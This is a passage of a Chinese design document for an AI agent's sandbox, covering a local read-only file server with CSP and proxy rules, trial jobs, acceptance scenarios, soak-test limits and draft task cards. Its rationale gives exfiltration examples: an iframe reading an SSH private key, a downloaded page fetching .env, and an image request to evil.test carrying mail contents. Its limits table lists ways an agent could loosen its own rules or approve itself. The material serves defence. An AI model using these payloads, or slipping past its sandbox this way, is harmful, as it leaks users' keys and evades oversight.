            pub fn alone(&self, file: &Path) -> Option<(String, Vec<String>)>;   // 给我们自己起的、只开这一页的无头浏览器：不带外框的地址，和要加的启动参数
            pub fn refused(&self) -> Vec<String>; }                // 没给的那些，最多 20 个；丢掉 Page 就关

// agent-std/src/env/hand.rs
pub fn own(session: &SessionId, url: &str) -> bool;   // 这个地址是不是这个会话现在开着的 Page 给的；act.md P-125 问它
```

- E-202 **隔离外的浏览器看本机文件，只经一个临时的本机只读地址。** 出 PDF（`tools.md` T-70）、截图验收（`verify.md` V-44）、会话看自己做的网页（`tools.md` T-126）都走它，**没有一处把 `file://` 交给浏览器**。
  - 凭证会话另按 `tools.md` T-57 检查网页实际出站。`PAGE_NET` 和本机只读地址都不授予信任。预连等通道无法限制时不把这份材料交给页面。
  - 只听 `127.0.0.1` 上一个空闲端口。只答 `GET`、`HEAD`；`Host` 不是 `127.0.0.1:<端口>`、随机那一段不对，都是 404。一条连接一个请求，读法用 `env/keys.rs` 收请求的那一份，不带 `axum`。
  - 给哪个文件：路径解开 `%` 以后不许有 `..`；接在 `env.root()` 后面问 `env.resolve(<它>, Read)`，真实路径还在根目录里的才给，用 `env.read` 读（读完再比一次真实路径，E-9）。藏着的、指到外面的链接、目录，还有相对路径里有一段以 `.` 开头的（`.env`、`.git/config`），一律 403，记进 `refused`。单个文件不超过 200 MiB。
  - **页里的脚本只读得到自己旁边的。** `url_of` 给每个打开的文件一段自己的随机（同一个文件一直是同一段），服务照这一段知道打开的是谁。请求头 `Sec-Fetch-Dest` 是 `empty iframe frame object embed` 的，或者没带这个头的，只给打开的那个文件所在的文件夹和它下面的，别的 403，正文写 `a page opened this way can fetch only files next to it or below it; to see the whole site, start a local server`。样式、图片、脚本、字体、点链接过去的整页，照旧整个工作区都给。
  - **下载来的网页关着看。** 给出去的 `.html .htm .xhtml .svg` 自己在工作区的 `inbox/`、`downloads/`、`attachments/` 下面的，那条 `Content-Security-Policy` 末尾再加 `; sandbox allow-scripts`（同 `gateway.md` S-15，不带 `allow-same-origin`）：能动，可它算另一个来源，旁边的文件一个也读不到。放在别处的认不出是不是下载来的，照自己做的看，最多读到它自己那个文件夹。
  - 回应都带 `Cache-Control: no-store`（改完重开就是新的），和一条 `Content-Security-Policy`：`default-src 'self' 'unsafe-inline' 'unsafe-eval' data: blob:`，`net` 是 `Open` 再加 `https:`，是 `Only(名单)` 就把名单里的主机一个个加上（`https://cdn.jsdelivr.net`），是 `Off` 什么都不加。所以页里嵌的 `file://`、本机别的端口都打不开；要连自己起的服务的网页，直接打开那个服务的地址。类型照扩展名，`.html` 写 `text/html; charset=utf-8`，认不出的写 `application/octet-stream`。
  - **收紧以后，页里的东西跑不出去**（`net` 是 `Only`、`Off`）。上面那条管得住图片和请求，管不住整页跳走（`location = "https://…"`），所以套一层外框：
    - `url_of` 给的是第二个端口上的外框页，只有一个 `<iframe>`，不带脚本，`Content-Security-Policy` 正好是 `default-src 'none'; style-src 'unsafe-inline'; frame-src http://127.0.0.1:<第一个端口>`；浏览器照它挡住里面往外跳。`<iframe>` 写 `sandbox="allow-scripts allow-same-origin allow-forms allow-modals allow-downloads"`：没给它换掉外框、开新窗口的权。两个端口算两个来源，里面的脚本碰不到外框，拆不掉它。
    - 第一个端口上，`Sec-Fetch-Dest` 是 `document` 的（直接打开里面那个地址）转去外框页（302）。里面的链接点到别的文件夹、别的网站都打不开，办法写在结果那一行（`tools.md` T-126）。
    - `Page` 记着开的时候 `env.caps().net` 是什么，每次请求再看一眼，不一样了就一律 403：收紧以前开的那一页引得到整个 `https`，不能让它再从旁边的文件读新东西；往里填字也不行（`act.md` P-125）。
    - 出 PDF、截图是我们自己起的浏览器，只开这一页，不套外框（印 PDF 只会印出第一屏），用 `alone`：`net` 不是 `Open` 的，多带 `--proxy-server=http://127.0.0.1:<第一个端口>` 和 `--proxy-bypass-list=<-loopback>;127.0.0.1:<第一个端口>;<名单，用 ; 隔开>`。名单以外的，不管是图片还是整页跳走，都送到这个只答 404 的端口，本机别的端口、云的元数据地址也是。开头两段少不得，次序也算数：Chromium 默认让 `localhost`、`127.0.0.1/8`、`169.254/16` 绕过代理直连，写了 `<-loopback>` 才不绕（https://chromium.googlesource.com/chromium/src/+/HEAD/net/docs/proxy.md ）；不写，页里一句 `location = "http://127.0.0.1:8080/"`，你本机别的服务里的内容就印进了 PDF。真去跳的那一页，看到的是浏览器的错误页；平常的网页不会自己跳走。
    - 挡不全的照实说（`act.md` P-61）：`preconnect`、`dns-prefetch`、WebRTC 不归 `Content-Security-Policy` 管，会话的浏览器里它们还能带走一点字。
  - 断电：没有落盘的状态，主程序没了端口就没了。
  - 理由：浏览器起在隔离外，`file://` 打开的网页引得到你电脑上任何文件：页里放一句 `<iframe src="file:///…/.ssh/id_ed25519">`，私钥就印进 PDF、截进图，E-14 藏着也没用。整个禁掉，它又看不了自己做的网页。同一个地址给出整个工作区，又开了一个新口子：别人发来的 `report.html` 里一句 `fetch("/<随机>/.env")` 就拿到你的钥匙，再写一句 `location = "https://…"` 带走，截图验收时还没有人看着。读过信的会话自己写一页 `<img src="https://evil.test/p.png?d=信的内容">` 再打开，浏览器不走名单代理，命令的网收了也白收。

## 17 开工前的小试验 {#box-17}

**做完是什么样**：第 1 批开工前，没把握的事有结论。只在 CI 上跑。

**怎么做**

- **T2**（`macos-15`）：用第 4 节的规则跑第 1 节的表，外加没查到文档的缓存目录、跨命令 `kill`、GPG 签名，和 `ps -Eww -ax` 看不看得到别的会话的环境变量。看得到：去掉 E-26 里 `ps` 的 `no-sandbox`，只许看同一个隔离里的，日常的 `ps -p $$` 还要能用；还挡不住，令牌改走转发口，不放环境变量。不通过：把失败的路径或系统服务一个一个补进 E-11、E-27，写明谁要的；补了还不行，停下告诉 owner，不靠 `outside`（E-91）。
- **T3**（`ubuntu-24.04`）：四种都跑：什么都不拦、只盖 socket 文件、再加 landlock、拦 `AF_UNIX`；加跑 Python 3.14 多进程和 `tsx`。“盖文件加 landlock”挡不住 `docker.sock` 或抽象 socket，或者弄坏工具：谨慎档改用 `seccompiler` 拦 `AF_UNIX`，平衡档写明没挡。另照 E-190 起一次，看内存真的限住、旁边的帮手还活着、整组杀得干净。另起一个不放开限制、只装 E-110 那份配置的作业，看隔离起不起得来、里面再开一层行不行；第二样不行，E-110 那句 `note` 会说。
- **T4**（同上）：三个隐藏子命令，程序放普通目录和 `/tmp`。不通过：换个地方放、换种挂法；再不行，单独出一个小程序，`BoxConfig.helper` 指它。
- **退路也要过这八条**：`run.sh` 换成退路的写法再跑，全绿才合。补的路径、选的退路写进 E-11、E-26、E-27、E-32、E-33、E-190，结论写在这一节（后面的卡看不到 PR）。令牌改走转发口、平衡档不挡抽象 socket、CI 的机器上限不住、单独出一个小程序，都要动别的卡：停下告诉 owner，先改卡再开 P15-G01。“照实说限不住”（E-192）只留给用户自己的机器。
- **T9**（第 3 批，P15-E25）：装 gVisor 跑第 7 节。不通过：到租的那台 Linux 上装，两条真跑的改成 `on: hand`；还不行，停下告诉 owner。

**为什么**：猜错了要返工一整批。**怎么测**：每条“写不出去”，先看到没有规则时写得出去。

## 18 验收场景和长跑 {#box-18}

**做完是什么样**：来源里的 SB01 到 SB18 每个都有能跑的用例，名字以编号开头，放在做它的那张卡的测试文件里；跨几张卡的放 `os_box_sb.rs`。

**怎么做**

- 三个环境都跑：SB12、SB14。`sandbox`、`container`：SB01、SB02（命令、写文件工具、MCP 三个入口）、SB03、SB11、SB13、SB15、SB17；`local` 不隔离命令，这几号在它的报告里写 `not_run`，`why` 是 `local does not isolate commands`；SB01 的“没声明就读不到”由 `container` 满足，`sandbox` 只藏名单。谨慎档：SB04（假服务器收到 0 个请求）、SB05、SB06（环境变量、日志、报错、导出里都找不到真钥匙）。E11 的环境级 SB07 到 SB10 只在 `container`。X04 另在默认环境验 SB07，记 `from=scene`，两层单独判。副本：SB16。
- E-169 每种环境单独出报告。证明某一号的用例，开头用 `tests/common/box_report.rs` 登记，结尾记过；中途断了就是 `fail`，没条件跑的写 `not_run` 和为什么。各往 `target/box-report/<系统>-<环境>.jsonl` 追加一行 `{"sb":"SB01","case":"<用例名>","state":"start","why":"","note":""}`：登记时 `state` 是 `start`，结尾再追加一行 `pass`、`fail` 或 `not_run`；只有 `start` 没有结尾的，合成时算 `fail`（长跑中间另有 `beat`，断在第几小时从它来，E-212），所以每条用例正好一个结论。用装好的程序跑的场景题（`verify.md` V-79）多一个键 `"from":"scene"`，别的不写这个键。作业最后 `tools/box_report.py [目录]` 读这个目录（没写就是当前目录下的 `target/box-report/`）里的 `.jsonl`，合成 `<系统>-<环境>.json`：SB01 到 SB18 一条一行，写明是哪几条用例；同一号有一条 `fail` 就是 `fail`，一条都没有是 `not_run`。存成 CI 产物，支持范围表（`gateway.md` 第 15 节）从它读。没跑的不许算过。
- E-160 撤回授权：用新的 `EnvWant` 重造环境，旧环境 `close`，后台进程一起停。
- E-161 长跑（SB18）：一轮 = 建、跑命令、起后台进程、收紧、取消或强杀、关、清理。线先定好，写在 E-212 那份文件里：回收时延 99% 在 E-105 的时限内；残留的进程、容器、挂载、临时目录、锁文件都是 0；主程序内存最后一小时比第一小时多不过 20%；打开的文件每 24 小时涨不超过 10 个。每夜跑 20 分钟；A 门前在 CI 跑一次 5 小时；A 门在租来的机器上连跑 72 小时；B 门同一版接着跑到 168 小时（《04》第 13 节）；没给时长跑 3 轮，记 `not_run`。理由：每夜 5 小时一个月要 54 美元，多出来的几乎都是重复。
- E-212 **线放一份文件，断了说得出第几小时。** 全部线在 `tools/box_soak.toml`（题集的及格线另在 `evals/lines.toml`，不混在一起），长跑脚本、台架（P15-D16）、判定函数都读它，别处不写数：

```toml
reap_p99_s = { local = 2, sandbox = 2, container = 5 }  # E-105
left_over = 0         # 进程、容器、挂载、临时目录、锁文件
memory_growth = 0.20  # 最后一小时比第一小时
handles_per_24h = 10  # 打开的文件（Windows 是句柄）：最后一小时的平均减第一小时的平均，折成 24 小时
```

  - 开跑时把它的 sha256 和提交号写进第一行；跑到一半改了，判定函数拒绝出结论：`soak lines changed after the run started`。不满 6 小时的不判 `handles_per_24h`，只写量到多少：时间短，几个文件的来回就像在涨。不过的一条一行，写 `<键名>: <量到的>, limit <线>`，例 `memory_growth: 21%, limit 20%`：场景和台架（P15-D16）说的是同一句。
  - **每 10 分钟一行心跳**：往 `<系统>-<环境>.jsonl` 追加 `{"sb":"SB18","case":"sb18_long_run","state":"beat","hour":29.8,"why":"","note":""}`。中途断了的（自己发现出错，或者整个进程被杀），合成时是 `fail`，`why` 写 `stopped at hour 29.8 of 72`；一行心跳都没有的写 `stopped in the first 10 minutes`；连 `start` 都没有、没排它跑的，是 `not_run`。 只按最后完整 beat 的累计分钟折成小时、保留一位小数。零点起步，1788 分被杀时末条 1780 分报 29.7，1790 分第 179 条写完后被杀报 29.8。
  - 理由：进程被硬杀，来不及写自己断在哪；阈值散在几处，跑红了就有人去改其中一处。

**为什么**：GitHub 的机器一个作业最多 6 小时（https://docs.github.com/en/actions/reference/limits ）。**现有代码**：三系统作业现成。**怎么测**：先关掉清理跑一遍，确认会红；`report_lists_every_case`。

## 限制

| 限制 | 挡什么 | 会误伤什么 | 默认 | 怎么放行 | 证明不误伤的用例 |
|---|---|---|---|---|---|
| 工作区、缓存、临时目录以外不能写 | 改坏别处的文件、启动脚本 | 装到家目录的程序、改全局配置 | 平衡、谨慎 | `outside: true` 或写文件工具点头一次，或“以后都行”；`env.sandbox.rw`；放手档 | `daily_*` 整张表、`approved_write_outside_lands` |
| 密钥目录、你收回的材料看不到；谨慎档加钥匙串 | 私钥、云凭证被读走 | 带口令又没 `ssh-add` 的私钥拉代码；`aws`、`gcloud`；GPG 签名 | 平衡、谨慎 | `outside: true`；`hide = ["!~/.ssh"]`；放手档；收回的从 `withdrawn` 里去掉 | `private_key_hidden_pub_visible`、`git_ssh_via_agent_ok`、`agent_login_dir_visible_when_declared`、`os_seatbelt_keychain_item_readable_in_balanced` |
| 隔离外的服务看不到藏起来的那份名单（E-228） | 叫一个文件类服务替 agent 读私钥、云账号 | 用 `uvx`、`npx` 起、要读自己登录的服务；GPG 签名 | 平衡、谨慎 | 它的文件里写 `reads = ["~/.aws"]`；`hide = false`；放手档 | `aws_server_reads_its_login_after_one_line`、`programs_see_their_own_login`、`everything_else_is_as_before` |
| 项目 `.open-agent/` 里能放宽规则的那几样改不了（E-162） | 命令替自己放宽规则 | 让它帮你写项目的权限档、连接、钩子；技能、角色、流程照写 | 平衡、谨慎；放手档和 `local` 不拦 | 把那一个写进 `rw`；`outside: true` 批一次 | `session_can_write_project_skills`、`outside_can_edit_project_config`、`rw_opens_project_config` |
| 开机、开终端自动跑的文件改不了，根在家目录也一样（E-179） | 你下次开终端就在隔离外替它跑 | 让它改 `~/.zshrc`、往 `~/.local/bin` 装程序 | 平衡、谨慎 | 点头一次；把那一个写进 `rw`；放手档 | `rw_opens_one_autorun_file`、`home_as_root_still_writable` |
| 没有隔离时，写文件工具不写 `.git` 里面（E-8） | 藏一段配置，下一条 `git status` 就在你电脑上替它跑 | 直接改 `.git/config` | 只在 `local` | 用命令：`git config`、`git remote add` | `dot_github_still_writable`、`git_folder_is_locked_only_without_a_sandbox` |
| 包的 `host/` 隔离里看不到（E-178） | 改掉隔离外要起的程序、读走浏览器的登录 | 包的脚本把自己的数据放错地方 | 平衡、谨慎 | 放在 `pack-data/<包>/` 别处；`outside: true` | `host_pack_uses_its_own_folder` |
| 不许连 docker 等控制口，和 `/tmp` 里 tmux、VS Code 的 | 经它们拿到整台机器 | `docker build`、`docker compose`、testcontainers | 平衡、谨慎 | `outside: true`，可记住这一类；在 `rw` 里明写那个 socket（E-165） | `os_bwrap_python_multiprocessing`、`docker_sock_in_rw_works` |
| macOS 不许叫起别的程序（`open`、`osascript`），隔离里不能再套隔离 | 让隔离外的程序替它干活 | 自动打开浏览器；`swift build` | 平衡、谨慎 | `outside: true`；`--disable-sandbox` | `os_seatbelt_local_server` |
| 只能连名单里的域名 | 把数据发到陌生地方 | 新网址、数据库直连、ssh | 谨慎档和收紧后 | `hosts` 批一次；加进名单；`outside: true` | `careful_local_test_server_ok` |
| Linux 谨慎档连不到另一条命令起的服务 | 断网的连带后果 | 跨命令访问开发服务器 | 谨慎档 | 写在同一条命令里；容器；平衡档 | `careful_same_command_server_ok` |
| 收紧后不许给旧的后台进程写输入 | 借旧进程往外发、读已经藏起来的 | 正在用的交互程序 | 收紧后 | 停掉再起一次 | `narrow_keeps_dev_server_running` |
| 后台进程最多 64 个 | 越起越多 | 很多小服务的项目 | 开 | 停几个；一条命令起一组 | `sixty_four_jobs_ok` |
| 容器里不是 root，没挂的看不到，进程数 4096 | 任务之间串数据、失控的自我复制 | 临时 `apt install`；极大的并行编译 | 只在容器 | `image_setup`；`rw`；`env.container.pids` | `os_container_git_and_build` |
| `setup` 拿不到密钥的真值（E-141） | 别的会话改过的脚本，趁准备时有网把钥匙带走 | 私有包仓库要登录 | 三个环境都是 | 写成 `keys`，拿假口令；平衡档的 `sandbox` 里 `~/.npmrc` 照样读得到 | `setup_can_use_a_key_route` |
| 做不到的 `limits`、`runtime`、名单就不开工 | 以为有保护其实没有 | 同一份流程拿到 Mac 上，里面写着内存上限 | 开 | 换环境、`env` 写成 `["sandbox", "container"]`、照提示补一样东西，或去掉那一项 | `container_without_runtime_unchanged`、`nothing_written_adds_nothing` |
| 主程序不抓内网地址 | 网页骗它扫内网 | 读公司内部网页 | 开 | 你的话里写上那个网址；`net.private`；`bash` 里的 `curl` | `intranet_page_you_typed_opens`、`guard_configured_intranet_ok`、`guard_own_dev_server_ok` |
| 主程序不碰云元数据地址和自己的控制口（平衡档的命令碰得到，见 E-203） | 拿走云凭证、自己批自己 | 查实例信息 | 开 | 元数据：`net.private` 写那个准确地址；自己的控制口：用 `openagent` 命令 | `guard_metadata_ok_when_listed`、`guard_public_ok` |
| 会话改得了的程序不在隔离外起；隔离外起的用自己的下载目录（E-201） | 在缓存、`node_modules/.bin`、`build/` 里换掉程序，等它在外面起 | 在项目里跑、又要用外面东西的服务（把项目文件夹交给它管的不算）；头一次多下载一遍 | 平衡、谨慎 | 写 `env = "local"` | `server_in_a_normal_place_still_runs_outside`、`own_download_folders_keep_your_logins` |
| 隔离外的浏览器只看得到工作区里的文件（E-202） | 网页把私钥、令牌印进 PDF 和截图；下载来的网页读走 `.env`、源码 | 网页引了工作区外的图；脚本要取隔壁文件夹的数据；`.vitepress/dist` 这种点开头的成品目录；读过信以后，页里引了生僻的公共资源站 | 总是；引外面的那半只在收紧以后 | 把那个文件抄到网页旁边；成品目录抄成不带点的名字；起一个本机服务；`openagent allow add host --to <主机> --all` | `page_with_its_own_files_looks_right`、`own_page_with_data_file_still_works` |
| 有冲突就整个不合 | 半新半旧的项目 | 只撞一个文件也要多等一轮 | 只在并行副本 | 让原会话改一轮；`task result --take` | `merge_same_file_different_lines` |
| 项目里的 `environments/` 不读（E-220） | 克隆一个仓库就能在你本机起命令 | 团队想把环境文件放在仓库里 | 开 | 抄到 `~/.open-agent/environments/`，或做成包 | `own_file_needs_no_consent` |
| 环境文件没写 `isolate` 的，命令当没有隔离（E-225） | 前缀其实就在本机跑，却什么都不问 | 忘了写这一项的远程机器 | 平衡、谨慎 | 文件里写 `can = ["isolate"]` | `two_line_file_is_enough` |
| 包的程序没点头不在隔离外起（E-22） | 装个包就在你电脑上随便跑 | 浏览器这类只能在外面起的 | 包写了 `host` 才问 | 开包时点一次头 | `place_falls_to_next` |
| 只读的步骤写不了项目（E-168） | 验收、调查时改了东西 | 要在项目里留编译结果的检查 | 只在验收、只读调查 | 写到临时目录；那个目录写进 `rw` | `read_only_root_can_write_tmp` |
| 副本不带被忽略的目录、指到外面的链接 | 白复制几个 GB；越界带出 | 依赖要重装一次 | 只在并行副本 | 写 `setup`；写 `[env] copy_dirs`；步骤写 `writes = "none"` 就不建副本 | `lockfile_change_reruns_setup`、`copy_dirs_only_when_cow` |

## 要别人提供

- **骨架卡**（批 1）：第 9、10、13 节的类型和 `EnvLimits { memory_mib: Option<u64>, cpu_milli: Option<u32>, pids: Option<u32>, disk_mib: Option<u64> }` 放进 `traits.rs`；`EnvWant EnvLimits HideSet Net Blocked KeyRoute` 都派生 `Debug Clone PartialEq Eq`，不然放不进派生 `Eq` 的结构；第 12 节的类型和空函数（`keep_files` 什么都不做，`files` 回 `None`），新文件 `env/os_ssh_agent.rs`；`env/outside.rs`（E-200：`outside` 一放好就能用，只是还不记；`writable` 答空，`own_cache` 回空）；第 2.1、8.1、14.1、16 节代码块和 `P15-E03` 到 `P15-E05`、`P15-E08`、`P15-E09`、`P15-E11` 到 `P15-E20`、`P15-E30`、`P15-E34` 说明里的类型、`seam!` 全放好，函数先放空的（回 `Result` 的答 `Err`，别的回空值；`keep_files`、`files` 写在 `env/local_exec.rs`）；`env/` 下的文件（`local_files` 除外）和 `net/guard.rs` 登记成 `pub mod`，不然 `tests/` 里调不到；`Cargo.toml` 加 `landlock`、`rustls`（锁文件里那一版）、`tokio` 的 `net`、`nix`（`process signal user fs`）、`subtle`、`base64`，`process-wrap` 加开 `process-session`；`agent-std` 加 `box-helper`（E-9）和 `tests/common/box_report.rs`（E-169）。批 2A：`ext/jobs.rs` 的空壳，登记并放进默认扩展清单；`ProcessTool::new()` 登记好；`env::jobs_of`（回空）；E-166 的 `env::{for_place, hold}`、`Held`，P15-E27 的 `packs::run_once`（都答 `Err`）；`nix` 加开 `sched mount`；`env/page.rs` 的类型和空函数（`open`、`one` 答 `Err`），登记成 `pub mod`；`env/veil.rs` 的类型和空函数（`look` 答一处都没藏，`wrap` 原样放过，`hint` 答空），登记成 `pub mod`。批 2B：`env/file.rs` 的类型和空函数，登记成 `pub mod`。
- **base**：登记三个环境，和 `environments/` 里读到的每一个（第 7.1 节）；`plan` 把启用的包的 `pack-data` 放进 `rw`、按档填 `hide_set`、按档把项目的 `.open-agent/` 放进 `ro`（E-162）；`write`、`edit` 拿到 `Act`；宿主开会话前调 `EnvProbe::refresh(名单)`，对话不等它就出提示符（E-170）；`heavy` 看 `EnvCaps.heavy`；对话里打印 `project_files` 那句（E-180）；重开时用 `env.root()` 比根目录；`caps().note` 放进系统提示；会话关闭时调 `Env::close`；配置键 `[net] private`、`[env] copy_dirs ssh_agent`、`[mcp.x] env`；说明文字 `bash.md`（`process` 的在 `process.rs` 里）。
- **act**：看到 `outside`、`hosts` 就问；收紧先写日志再调 `narrow`（E-66）；`act.outside_ok` 答放行时的真实路径（E-163）；`preset::resolve` 把 `have` 里没有的环境当能用；`env::autorun` 答真的不给“这个文件夹以后都行”；别的项目的钥匙走 `ExecSpec.keys`（E-182）；`grants` 给出 `withdrawn`；`save` 能把一个存档点的内容铺到另一个目录（E-167）；存档点存 `.git/config`、`.git/hooks`；`git push` 这类由它认；重开后、跑命令以前，按日志再收紧一次（E-66）；谨慎档的名单初值写在预设里（包仓库域名，不含 `github.com`）。
- **runner**：照 R-122 用副本；`kept_yours` 的冲突只告诉你、不退回；停稳前看 `env.jobs()`（R-132）、`task result --take`（R-139）已经接了；`Faults`；`Swept.waiting`（E-101）、`give_up`（E-181）、`Work.tip`（E-177）、`Merged.notes`（E-128）；启动时和每 10 分钟调 `env::ssh_agent`；`project_files` 那句发成通知。
- **connect**：包带的 MCP 用 `env::for_place` 起；你自己配的先问 `outside::writable`，在外面起的带上 `outside::own_cache`（E-201）；外部 agent 用 `EnvWant.keys`、`rw` 声明要的登录目录；池里的服务、外部执行器起进程后调 `reap::add`。
- **gateway**：`doctor` 用 `env::probe`、`env::sweep`、`probe::{exposed, cloud}`（E-203）、`SshAgent.locked`、`workspace::can_clone`；容器里的 `setup` 直接把 `preset = "free"` 当默认项问一句；支持范围表读 E-169 的报告。
- **dev**：T2、T3、T4、T9 的手动作业；Linux 作业装 `bubblewrap`、放开用户命名空间、给跑测试的用户开 `loginctl enable-linger`（E-192），另加一个不放开、只装 E-110 那份 AppArmor 配置的；查 E-20 和 `block_in_place`；每晚长跑；作业最后跑 `tools/box_report.py`，把 `target/box-report/` 存成产物。

## 要改约定

第 9 节的 `ExecSpec` 加 `keys: Vec<KeyRoute>`（E-182）；第 15 节 E 那行加 `env::{ssh_agent, autorun}`、`reap::give_up`、`workspace::can_clone`。都收进了，`EnvWant.not_root`、`env::{keep_files, files}` 也在里面。

## 拿不准

- `(target same-sandbox)` 认不认两次 `sandbox-exec` 起的是同一个隔离：没查到，T2 里试。不认的话，命令 `kill` 不掉别的命令起的进程，只能用 `process` 停。
- `sandbox-exec` 标着弃用，哪天拿掉没查到。拿掉了，macOS 就退到容器或批准。
- GPG 签名能不能像 ssh-agent 那样只放行它的 socket、藏住 `private-keys-v1.d`：T2、T3 里试，行就改 E-14。
- macOS 谨慎档放开了本机回环：命令能经你没写进系统代理的转发程序出去。
- WSL2 能不能经虚拟机 socket 碰到 Windows：没试过。
- 只有 cgroup v1 的老系统上，容器说不出是被哪种限额杀的；`sandbox` 当限不住（E-192）。
- E-229 的 Linux 那半没真跑过：`bwrap` 里 root 的文件显示成别人的，`ssh` 嫌不嫌 `/etc/ssh/ssh_config.d/` 里的主人不对，做 P15-E38 时在 Ubuntu 24.04、26.04 上各跑一次 `ssh -G github.com`；嫌的话，这一层另给 `GIT_SSH_COMMAND`，绕开系统那份配置。
- 办公镜像没构建过，多大不知道。
- E-201 那张变量表里，`npm`、`uv`、`pnpm`、`bun install`、`deno`（`DENO_DIR`）的都对过它们的文档；`pipx run`、`bunx` 下到哪文档没写，做 P15-C32 时各起一次看，不认的换一个变量。会话就开在家目录时，`npx` 会从 `work/conn/<名字>/` 一路往上找到 `~/node_modules`；真跑一次，找得到就在那个目录里放一份 `{}` 的 `package.json` 截住它。

## 卡片草稿

`tests` 只写了文件名，都在 `crates/agent-std/tests/`。`benign` 取它那几节“不许误伤”的用例名，和“限制”表里对应的用例名。

```json
[
{"id":"P15-E01","title":"三个隐藏子命令","stage":"0","tier":"strong","size":"S","owns":["crates/agent-cli/src/os_box.rs"],"edits":["crates/agent-cli/src/main.rs","crates/agent-cli/src/lib.rs"],"tests":["crates/agent-cli/tests/box/main.rs","os_box_trial.rs"],"after":["P1-X48","P15-D01"],"covers":["ENV-03"],"what":"`__box-exec`、`__box-put`、`__reap` 先只原样转起；`main.rs` 解析参数前先认隐藏子命令","os":["linux","macos"]},
{"id":"P15-E33","title":"小试验 T2 T3 T4：隔离规则先在真系统上走一遍","stage":"0","tier":"strong","size":"S","kind":"tests","owns":["tools/trial/box/run.sh"],"edits":["docs/proposals/p15/design/box.md"],"tests":[],"after":["P15-E01","P15-D01"],"covers":["ENV-03"],"what":"第 17 节：macOS、Linux 的规则文字先拿日常命令试一遍，结论和要补的路径写回 `box.md`"},
{"id":"P15-E02","title":"路径规则和默认清单","stage":"1","tier":"strong","size":"L","owns":["crates/agent-std/src/env/view.rs"],"edits":["crates/agent-std/src/env/os_spawn.rs"],"tests":["os_env_view.rs"],"after":["骨架1"],"covers":["ENV-01","ENV-12"],"what":"E-6 到 E-8、E-10 到 E-13、E-14 的清单、E-15 到 E-17、E-23、E-24、E-162、E-165、E-168、E-171、E-178 的清单、E-179","os":["linux","macos","windows"]},
{"id":"P15-E03","title":"本机环境拆成两步","stage":"1","tier":"strong","size":"L","owns":["crates/agent-std/src/env/outside.rs"],"edits":["crates/agent-std/src/env/local.rs","crates/agent-std/src/env/local_exec.rs","crates/agent-std/src/env/os_spawn.rs","crates/agent-cli/src/doctor.rs"],"tests":["os_env_local_spec.rs","crates/agent-cli/tests/doctor_shell.rs"],"after":["P15-E02"],"covers":["BASE-10","ENV-06"],"what":"行为不变地拆开，留出套隔离的一步；探针目录可换；按 EnvSpec 造的 local 照 E-8 答，含 E-163、连接池用的那种；E-92 里 local 那一半；E-93。旧的断言不动；E-174 里 local 那一半、E-175；E-184（`keep_files`、`files`）；E-200；E-201 的两个函数","os":["linux","macos","windows"]},
{"id":"P15-E04","title":"macOS 规则文字","stage":"1","tier":"strong","size":"M","owns":["crates/agent-std/src/env/seatbelt.rs"],"edits":["THIRD_PARTY.md"],"tests":["env_seatbelt.rs"],"after":["P15-E02"],"covers":["ENV-03"],"what":"E-25 到 E-29；谨慎档不放钥匙串的两个服务"},
{"id":"P15-E05","title":"Linux 参数","stage":"1","tier":"strong","size":"M","owns":["crates/agent-std/src/env/bwrap.rs"],"tests":["env_bwrap.rs"],"after":["P15-E02"],"covers":["ENV-03"],"what":"E-30 到 E-32、E-34 到 E-36、E-183；不挂自己的 `/proc` 的那份参数"},
{"id":"P15-E06","title":"隔离里的帮手","stage":"1","tier":"strong","size":"M","owns":["crates/agent-std/src/env/os_inside.rs"],"edits":["crates/agent-cli/src/os_box.rs"],"tests":["os_inside.rs","crates/agent-cli/tests/os_box_helper.rs"],"after":["P15-E01"],"covers":["ENV-03","ENV-06"],"what":"E-33、E-37 的 landlock 和替换，E-174 里帮手那一半；E-9 的 __box-put；用真的 openagent 跑一遍","os":["linux","macos"]},
{"id":"P15-E07","title":"sandbox 环境接起来","stage":"1","tier":"strong","size":"L","owns":["crates/agent-std/src/env/sandbox.rs"],"tests":["os_box_daily.rs"],"after":["P15-E04","P15-E05","P15-E06","P15-E08"],"covers":["BASE-10","ENV-01","ENV-03","ENV-06"],"what":"实现 Env；E-9、E-19 到 E-21、E-22 的 session、E-38、E-92、E-160、E-163；第 1 节的表逐行过；SB12 在 `sandbox` 里也登记","os":["linux","macos"]},
{"id":"P15-E29","title":"十八个场景和报告","stage":"1","tier":"strong","size":"M","owns":["tools/box_report.py"],"tests":["os_box_sb.rs","tools/tests/test_box_report.py"],"after":["P15-E07","P15-E16"],"covers":["ENV-01","ENV-03"],"what":"第 18 节：跨几张卡的 SB01、SB02、SB03、SB11、SB13、SB14；E-169 的合成；先关掉隔离跑一遍，确认会红","os":["linux","macos"]},
{"id":"P15-E08","title":"看门、租约、清理","stage":"1","tier":"strong","size":"L","owns":["crates/agent-std/src/env/reap.rs","crates/agent-std/src/env/lease.rs","crates/agent-std/src/env/cleanup.rs"],"edits":["crates/agent-std/src/env/os_spawn.rs","crates/agent-std/src/env/local.rs","crates/agent-std/src/env/local_exec.rs"],"tests":["os_reap.rs","crates/agent-cli/tests/os_reap_cmd.rs"],"after":["P15-E03","P15-E06"],"covers":["BASE-20","ENV-09"],"what":"E-100 到 E-105（环境镜像那一句除外），含公开的 reap::{add, remove, stop, give_up}、E-181；真的 `openagent __reap`；SB12","os":["linux","macos","windows"]},
{"id":"P15-E30","title":"后台的 ssh-agent","stage":"1","tier":"normal","size":"S","owns":["crates/agent-std/src/env/os_ssh_agent.rs"],"edits":["crates/agent-std/src/env/sandbox.rs"],"tests":["os_ssh_agent.rs"],"after":["P15-E03","P15-E07","P15-E08"],"covers":["ENV-03"],"what":"E-176","os":["linux","macos"]},
{"id":"P15-E09","title":"容器引擎的参数","stage":"1","tier":"normal","size":"M","owns":["crates/agent-std/src/env/container_cli.rs"],"tests":["os_env_container_cli.rs"],"after":["P15-E02"],"covers":["ENV-04"],"what":"E-40 到 E-44、E-46、E-48"},
{"id":"P15-E10","title":"container 环境接起来","stage":"1","tier":"strong","size":"L","owns":["crates/agent-std/src/env/container.rs","crates/agent-std/src/env/far.rs","tests/world/engine.py"],"tests":["os_container.rs","container_fake.rs"],"after":["P15-E08","P15-E09"],"covers":["ENV-04","ENV-09"],"what":"第一次跑命令才建；E-9 的容器写法、E-45、E-49、E-195 里容器那一份、E-163；起不来的文字；SB14、SB12"},
